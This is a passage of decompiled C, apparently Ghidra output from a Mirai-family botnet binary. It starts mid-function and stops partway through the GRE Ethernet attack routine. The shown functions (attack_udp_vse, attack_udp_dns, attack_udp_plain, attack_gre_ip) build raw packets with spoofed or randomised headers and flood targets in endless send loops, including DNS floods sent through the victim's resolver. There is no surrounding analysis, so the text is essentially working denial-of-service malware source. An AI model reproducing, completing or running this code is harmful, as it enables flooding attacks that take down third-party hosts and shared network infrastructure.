            uVar16 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar16;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar7;
          }
          if ((uVar10 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar7;
          }
          if ((uVar11 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar7;
          }
          if (cVar6 != '\0') {
            rand_str((int)__buf + 0x1c,uVar20);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar7 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  uVar20 + 8);
          *(undefined2 *)((int)__buf + 0x1a) = uVar7;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_54,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while ((int)local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_00015f08) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: attack_udp_vse @ 00015f0c
// ---------------------------------------------------------

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort uVar5;
  undefined2 uVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  int __fd;
  int iVar11;
  undefined1 *puVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  sockaddr *__addr;
  void *__buf;
  uint uVar16;
  int local_34;
  uint local_30;
  int local_2c;
  
  local_2c = *DAT_000163a4;
  pvVar7 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(0x1d);
  uVar10 = table_retrieve_val(0x1d,&local_30);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_34 = 1;
    iVar11 = setsockopt(__fd,0,3,&local_34,4);
    if (iVar11 != -1) {
      local_34 = 0;
      if (param_1 != 0) {
        uVar14 = (uVar8 & 0xff) << 8 | (uVar8 & 0xffff) >> 8;
        uVar15 = (uVar9 & 0xff) << 8 | (uVar9 & 0xffff) >> 8;
        uVar1 = uVar5 << 8 | uVar5 >> 8;
        if (cVar4 == '\0') {
          do {
            iVar11 = local_34;
            puVar12 = (undefined1 *)calloc(0x80,1);
            puVar12[1] = uVar2;
            *(undefined1 **)((int)pvVar7 + iVar11 * 4) = puVar12;
            *puVar12 = 0x45;
            puVar12[8] = uVar3;
            *(undefined4 *)(puVar12 + 0xc) = LOCAL_ADDR;
            *(ushort *)(puVar12 + 4) = uVar1;
            *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(iVar11 * 0x18 + param_2 + 0x10);
            *(uint *)(puVar12 + 0x14) = uVar14 | uVar15 << 0x10;
            uVar16 = (local_30 & 0xffff) + 0x20;
            uVar13 = (local_30 & 0xffff) + 0xc;
            *(ushort *)(puVar12 + 2) = (ushort)((uVar16 & 0xff) << 8) | (ushort)(uVar16 >> 8) & 0xff
            ;
            *(ushort *)(puVar12 + 0x18) =
                 (ushort)((uVar13 & 0xff) << 8) | (ushort)(uVar13 >> 8) & 0xff;
            puVar12[9] = 0x11;
            *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
            util_memcpy(puVar12 + 0x20,uVar10);
            local_34 = local_34 + 1;
          } while (local_34 < (int)param_1);
        }
        else {
          do {
            iVar11 = local_34;
            puVar12 = (undefined1 *)calloc(0x80,1);
            *(ushort *)(puVar12 + 4) = uVar1;
            *(undefined1 **)((int)pvVar7 + iVar11 * 4) = puVar12;
            *puVar12 = 0x45;
            puVar12[1] = uVar2;
            *(short *)(puVar12 + 0x14) = (short)uVar14;
            *(undefined4 *)(puVar12 + 0xc) = LOCAL_ADDR;
            puVar12[8] = uVar3;
            *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(iVar11 * 0x18 + param_2 + 0x10);
            *(short *)(puVar12 + 0x16) = (short)uVar15;
            uVar16 = (local_30 & 0xffff) + 0x20;
            uVar13 = (local_30 & 0xffff) + 0xc;
            *(ushort *)(puVar12 + 2) = (ushort)((uVar16 & 0xff) << 8) | (ushort)(uVar16 >> 8) & 0xff
            ;
            *(ushort *)(puVar12 + 0x18) =
                 (ushort)((uVar13 & 0xff) << 8) | (ushort)(uVar13 >> 8) & 0xff;
            *(undefined2 *)(puVar12 + 6) = 0x40;
            puVar12[9] = 0x11;
            *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
            util_memcpy(puVar12 + 0x20,uVar10);
            local_34 = local_34 + 1;
          } while (local_34 < (int)param_1);
        }
      }
      do {
        do {
          local_34 = 0;
        } while (param_1 == 0);
        do {
          __buf = *(void **)((int)pvVar7 + local_34 * 4);
          iVar11 = local_34 * 0x18 + param_2;
          if (*(byte *)(iVar11 + 0x14) < 0x20) {
            uVar15 = *(uint *)(iVar11 + 0x10);
            uVar14 = rand_next();
            uVar14 = (uVar15 << 0x18 | (uVar15 >> 8 & 0xff) << 0x10 | (uVar15 >> 0x10 & 0xff) << 8 |
                     uVar15 >> 0x18) + (uVar14 >> (uint)*(byte *)(local_34 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar14 * 0x1000000 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                 uVar14 >> 0x18;
          }
          if (uVar5 == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if ((uVar8 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_30 + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar6;
          __addr = (sockaddr *)(local_34 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_30 + 0x20,0x4000,__addr,0x10);
          local_34 = local_34 + 1;
        } while (local_34 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_000163a4) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: attack_udp_dns @ 000163a8
// ---------------------------------------------------------

void attack_udp_dns(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  undefined2 uVar9;
  void *pvVar10;
  int iVar11;
  undefined4 uVar12;
  int __fd;
  int iVar13;
  undefined1 *puVar14;
  uint uVar15;
  char *pcVar16;
  char cVar17;
  uint uVar18;
  sockaddr *__addr;
  void *__buf;
  char *pcVar19;
  uint uVar20;
  char *pcVar21;
  char *pcVar22;
  int local_34;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000168c4;
  pvVar10 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0x35);
  uVar8 = attack_get_opt_int(param_3,param_4,9,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0,0xc);
  iVar11 = attack_get_opt_str(param_3,param_4,8,0);
  uVar12 = get_dns_resolver();
  if (iVar11 != 0) {
    local_34 = util_strlen(iVar11);
    __fd = socket(2,3,0x11);
    if (__fd != -1) {
      local_30 = 1;
      iVar13 = setsockopt(__fd,0,3,&local_30,4);
      if (iVar13 != -1) {
        uVar20 = (uint)bVar4;
        local_30 = 0;
        if (param_1 != 0) {
          uVar18 = local_34 + uVar20 & 0xffff;
          uVar15 = uVar18 + 0x1b;
          uVar18 = uVar18 + 0x2f;
          do {
            iVar13 = local_30;
            puVar14 = (undefined1 *)calloc(600,1);
            pcVar19 = puVar14 + uVar20 + 0x29;
            puVar14[0x28] = bVar4;
            *(undefined1 **)((int)pvVar10 + iVar13 * 4) = puVar14;
            pcVar21 = pcVar19 + 1;
            puVar14[1] = uVar1;
            *(ushort *)(puVar14 + 2) = (ushort)((uVar18 & 0xff) << 8) | (ushort)(uVar18 >> 8) & 0xff
            ;
            *(ushort *)(puVar14 + 4) = uVar5 << 8 | uVar5 >> 8;
            puVar14[8] = uVar2;
            *puVar14 = 0x45;
            if (cVar3 != '\0') {
              *(undefined2 *)(puVar14 + 6) = 0x40;
            }
            *(undefined4 *)(puVar14 + 0x10) = uVar12;
            *(ushort *)(puVar14 + 0x14) = uVar6 << 8 | uVar6 >> 8;
            *(ushort *)(puVar14 + 0x16) = uVar7 << 8 | uVar7 >> 8;
            *(ushort *)(puVar14 + 0x18) =
                 (ushort)((uVar15 & 0xff) << 8) | (ushort)(uVar15 >> 8) & 0xff;
            *(ushort *)(puVar14 + 0x1c) = uVar8 << 8 | uVar8 >> 8;
            *(undefined2 *)(puVar14 + 0x1e) = 1;
            *(undefined4 *)(puVar14 + 0xc) = LOCAL_ADDR;
            puVar14[9] = 0x11;
            *(undefined2 *)(puVar14 + 0x20) = 0x100;
            util_memcpy(pcVar21,iVar11,local_34 + 1);
            pcVar22 = pcVar19;
            if (local_34 < 1) {
              cVar17 = '\0';
            }
            else {
              cVar17 = '\0';
              pcVar16 = (char *)(iVar11 + -1);
              do {
                pcVar16 = pcVar16 + 1;
                if (*pcVar16 == '.') {
                  *pcVar22 = cVar17;
                  cVar17 = '\0';
                  pcVar22 = pcVar21;
                }
                else {
                  cVar17 = cVar17 + '\x01';
                }
                pcVar21 = pcVar21 + 1;
              } while (pcVar16 != (char *)(iVar11 + -1) + local_34);
            }
            *pcVar22 = cVar17;
            local_30 = local_30 + 1;
            pcVar19 = pcVar19 + local_34 + 2;
            pcVar19[0] = '\0';
            pcVar19[1] = '\x01';
            pcVar19[2] = '\0';
            pcVar19[3] = '\x01';
          } while (local_30 < (int)param_1);
        }
        local_34 = local_34 + uVar20;
        do {
          do {
            local_30 = 0;
          } while (param_1 == 0);
          do {
            __buf = *(void **)((int)pvVar10 + local_30 * 4);
            if (uVar5 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar9;
            }
            if (uVar6 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 0x14) = uVar9;
            }
            if (uVar7 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 0x16) = uVar9;
            }
            if (uVar8 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 0x1c) = uVar9;
            }
            rand_alphastr((int)__buf + 0x29,uVar20);
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar9 = checksum_generic(__buf,0x14);
            *(undefined2 *)((int)__buf + 10) = uVar9;
            *(undefined2 *)((int)__buf + 0x1a) = 0;
            uVar9 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                    local_34 + 0x1b);
            *(undefined2 *)((int)__buf + 0x1a) = uVar9;
            __addr = (sockaddr *)(local_30 * 0x18 + param_2);
            *(undefined4 *)(__addr->sa_data + 2) = uVar12;
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,local_34 + 0x2f,0x4000,__addr,0x10);
            local_30 = local_30 + 1;
          } while (local_30 < (int)param_1);
        } while( true );
      }
      close(__fd);
    }
  }
  if (local_2c == *DAT_000168c4) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: attack_udp_plain @ 000168c8
// ---------------------------------------------------------

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  void *pvVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int *piVar11;
  size_t sVar12;
  undefined4 *puVar13;
  undefined4 *local_58;
  ushort local_54;
  sockaddr local_3c;
  int local_2c;
  
  local_2c = *DAT_00016b5c;
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  local_3c.sa_family = 0;
  local_3c.sa_data[0] = '\0';
  local_3c.sa_data[1] = '\0';
  local_3c.sa_data[2] = '\0';
  local_3c.sa_data[3] = '\0';
  local_3c.sa_data[4] = '\0';
  local_3c.sa_data[5] = '\0';
  local_3c.sa_data[6] = '\0';
  local_3c.sa_data[7] = '\0';
  local_3c.sa_data[8] = '\0';
  local_3c.sa_data[9] = '\0';
  local_3c.sa_data[10] = '\0';
  local_3c.sa_data[0xb] = '\0';
  local_3c.sa_data[0xc] = '\0';
  local_3c.sa_data[0xd] = '\0';
  if (uVar3 == 0xffff) {
    local_54 = rand_next();
  }
  else {
    local_54 = uVar3 << 8 | uVar3 >> 8;
  }
  if (param_1 != 0) {
    piVar11 = (int *)((int)pvVar5 + -4);
    puVar13 = (undefined4 *)((int)pvVar4 + -4);
    sVar12 = 0;
    do {
      pvVar7 = calloc(0xffff,1);
      puVar13 = puVar13 + 1;
      *puVar13 = pvVar7;
      uVar3 = uVar2 << 8 | uVar2 >> 8;
      if (uVar2 == 0xffff) {
        uVar3 = rand_next();
      }
      *(ushort *)param_2->sa_data = uVar3;
      iVar8 = socket(2,2,0x11);
      piVar11 = piVar11 + 1;
      *piVar11 = iVar8;
      if (iVar8 == -1) {
        if (local_2c == *DAT_00016b5c) {
          return;
        }
                    /* WARNING: Subroutine does not return */
        __stack_chk_fail();
      }
      local_3c.sa_data._0_2_ = local_54;
      local_3c.sa_family = 2;
      local_3c.sa_data[2] = '\0';
      local_3c.sa_data[3] = '\0';
      local_3c.sa_data[4] = '\0';
      local_3c.sa_data[5] = '\0';
      bind(iVar8,&local_3c,0x10);
      if ((byte)param_2[1].sa_data[2] < 0x20) {
        uVar10._0_2_ = param_2[1].sa_family;
        uVar10._2_1_ = param_2[1].sa_data[0];
        uVar10._3_1_ = param_2[1].sa_data[1];
        uVar9 = rand_next();
        uVar9 = (uVar10 << 0x18 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                uVar10 >> 0x18) + (uVar9 >> param_2[1].sa_data[2]);
        *(uint *)(param_2->sa_data + 2) =
             uVar9 * 0x1000000 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
             uVar9 >> 0x18;
      }
      sVar12 = sVar12 + 1;
      connect(iVar8,param_2,0x10);
      param_2 = (sockaddr *)(param_2[1].sa_data + 6);
    } while (sVar12 != param_1);
  }
  local_58 = (undefined4 *)((int)pvVar4 + -4);
  uVar6 = uVar6 & 0xffff;
  while (cVar1 != '\0') {
    iVar8 = 0;
    piVar11 = (int *)((int)pvVar5 + -4);
    puVar13 = local_58;
    do {
      puVar13 = puVar13 + 1;
      pvVar4 = (void *)*puVar13;
      iVar8 = iVar8 + 1;
      rand_str(pvVar4,uVar6);
      piVar11 = piVar11 + 1;
      send(*piVar11,pvVar4,uVar6,0x4000);
    } while (iVar8 < (int)param_1);
  }
  do {
    iVar8 = 0;
    piVar11 = (int *)((int)pvVar5 + -4);
    puVar13 = local_58;
    do {
      puVar13 = puVar13 + 1;
      piVar11 = piVar11 + 1;
      iVar8 = iVar8 + 1;
      send(*piVar11,(void *)*puVar13,uVar6,0x4000);
    } while (iVar8 < (int)param_1);
  } while( true );
}

// ---------------------------------------------------------
// Function: attack_gre_ip @ 00016b60
// ---------------------------------------------------------

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  int __fd;
  int iVar15;
  undefined1 *puVar16;
  undefined4 uVar17;
  sockaddr *__addr;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  void *__buf;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000172e8;
  pvVar9 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar14 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_30 = 1;
    iVar15 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar15 != -1) {
      uVar19 = uVar10 & 0xffff;
      uVar20 = uVar11 & 0xffff;
      uVar21 = uVar12 & 0xffff;
      local_30 = 0;
      if (param_1 != 0) {
        uVar18 = uVar13 & 0xffff;
        uVar22 = (uVar18 + 0x34 & 0xff) << 8 | uVar18 + 0x34 >> 8 & 0xff;
        uVar23 = (uVar18 + 0x1c & 0xff) << 8 | uVar18 + 0x1c >> 8 & 0xff;
        uVar1 = (ushort)((uVar18 + 8 & 0xff) << 8) | (ushort)(uVar18 + 8 >> 8) & 0xff;
        uVar11 = (uVar11 & 0xff) << 8 | uVar20 >> 8;
        uVar18 = (~uVar19 & 0xff) << 8 | ~uVar19 >> 8 & 0xff;
        uVar10 = (uVar10 & 0xff) << 8 | uVar19 >> 8;
        uVar25 = uVar22 | uVar10 << 0x10;
        uVar24 = uVar23 | uVar18 << 0x10;
        uVar12 = (uVar12 & 0xff) << 8 | uVar21 >> 8;
        uVar26 = uVar11 | uVar12 << 0x10;
        if (cVar4 == '\0') {
          if (cVar6 == '\0') {
            do {
              iVar15 = local_30;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x1a) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x18] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x19] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 8;
              puVar16[0x20] = uVar3;
              puVar16[0x21] = 0x11;
              iVar15 = rand_next();
              *(ushort *)(puVar16 + 0x30) = uVar1;
              *(int *)(puVar16 + 0x28) = 0x3ff - iVar15;
              *(uint *)(puVar16 + 0x2c) = uVar26;
              local_30 = local_30 + 1;
              *(int *)(puVar16 + 0x24) = iVar15;
            } while (local_30 < (int)param_1);
          }
          else {
            do {
              iVar15 = local_30;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x1a) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x18] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x19] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 8;
              puVar16[0x20] = uVar3;
              puVar16[0x21] = 0x11;
              uVar17 = rand_next();
              *(ushort *)(puVar16 + 0x30) = uVar1;
              local_30 = local_30 + 1;
              *(undefined4 *)(puVar16 + 0x24) = uVar17;
              *(uint *)(puVar16 + 0x2c) = uVar26;
              *(undefined4 *)(puVar16 + 0x28) = *(undefined4 *)(puVar16 + 0x10);
            } while (local_30 < (int)param_1);
          }
        }
        else if (cVar6 == '\0') {
          do {
            iVar15 = local_30;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *(int *)(puVar16 + 0xc) = iVar14;
            puVar16[1] = uVar2;
            *(uint *)(puVar16 + 2) = uVar25;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            *puVar16 = 0x45;
            puVar16[0x18] = 0x45;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x1e) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x19] = uVar2;
            *(undefined2 *)(puVar16 + 0x16) = 8;
            *(uint *)(puVar16 + 0x1a) = uVar24;
            puVar16[0x21] = 0x11;
            puVar16[0x20] = uVar3;
            iVar15 = rand_next();
            *(int *)(puVar16 + 0x28) = 0x3ff - iVar15;
            *(ushort *)(puVar16 + 0x30) = uVar1;
            local_30 = local_30 + 1;
            *(uint *)(puVar16 + 0x2c) = uVar26;
            *(int *)(puVar16 + 0x24) = iVar15;
          } while (local_30 < (int)param_1);
        }
        else {
          do {
            iVar15 = local_30;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *puVar16 = 0x45;
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(short *)(puVar16 + 2) = (short)uVar22;
            *(short *)(puVar16 + 4) = (short)uVar10;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(int *)(puVar16 + 0xc) = iVar14;
            *(short *)(puVar16 + 0x1a) = (short)uVar23;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            puVar16[1] = uVar2;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x1e) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x18] = 0x45;
            *(undefined2 *)(puVar16 + 0x16) = 8;
            puVar16[0x19] = uVar2;
            puVar16[0x21] = 0x11;
            *(short *)(puVar16 + 0x1c) = (short)uVar18;
            puVar16[0x20] = uVar3;
            uVar17 = rand_next();
            *(short *)(puVar16 + 0x2c) = (short)uVar11;
            local_30 = local_30 + 1;
            *(ushort *)(puVar16 + 0x30) = uVar1;
            *(undefined4 *)(puVar16 + 0x24) = uVar17;
            *(short *)(puVar16 + 0x2e) = (short)uVar12;
            *(undefined4 *)(puVar16 + 0x28) = *(undefined4 *)(puVar16 + 0x10);
          } while (local_30 < (int)param_1);
        }
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar15 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar9 + local_30 * 4);
          if (*(byte *)(iVar15 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar15 + 0x10);
            uVar10 = rand_next();
            uVar10 = (uVar11 << 0x18 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                     uVar11 >> 0x18) + (uVar10 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar10 * 0x1000000 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                 uVar10 >> 0x18;
            if (iVar14 != -1) goto LAB_00016ecc;
LAB_00016fe4:
            uVar17 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar17;
            if (uVar19 != 0xffff) goto LAB_00016ed8;
LAB_00016ff8:
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x1c) = 999 - sVar8;
            if (uVar20 != 0xffff) goto LAB_00016ee4;
LAB_0001701c:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar7;
            if (uVar21 != 0xffff) goto LAB_00016ef0;
LAB_00017030:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar7;
            if (cVar6 != '\0') {
              uVar17 = *(undefined4 *)((int)__buf + 0x10);
              goto LAB_00016f00;
            }
LAB_00017048:
            uVar17 = rand_next();
            *(undefined4 *)((int)__buf + 0x28) = uVar17;
          }
          else {
            if (iVar14 == -1) goto LAB_00016fe4;
LAB_00016ecc:
            if (uVar19 == 0xffff) goto LAB_00016ff8;
LAB_00016ed8:
            if (uVar20 == 0xffff) goto LAB_0001701c;
LAB_00016ee4:
            if (uVar21 == 0xffff) goto LAB_00017030;
LAB_00016ef0:
            if (cVar6 == '\0') goto LAB_00017048;
            uVar17 = *(undefined4 *)((int)__buf + 0x10);
LAB_00016f00:
            *(undefined4 *)((int)__buf + 0x28) = uVar17;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x34,uVar13);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar7 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar7;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar7 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),uVar13 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar7;
          __addr = (sockaddr *)(param_2 + local_30 * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_30 * 0x18) = 2;
          sendto(__fd,__buf,uVar13 + 0x34,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c != *DAT_000172e8) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}

// ---------------------------------------------------------
// Function: attack_gre_eth @ 000172ec
// ---------------------------------------------------------

void attack_gre_eth(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  int __fd;
  int iVar15;
  undefined1 *puVar16;
  undefined4 uVar17;
  sockaddr *__addr;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  void *__buf;
  uint uVar25;
  uint uVar26;
  int local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c;
  
  local_2c = *DAT_00017ae0;
  pvVar9 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar14 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c = 1;
    iVar15 = setsockopt(__fd,0,3,&local_3c,4);
    if (iVar15 != -1) {
      uVar19 = uVar10 & 0xffff;
      uVar20 = uVar11 & 0xffff;
      uVar21 = uVar12 & 0xffff;
      local_3c = 0;
      if (param_1 != 0) {
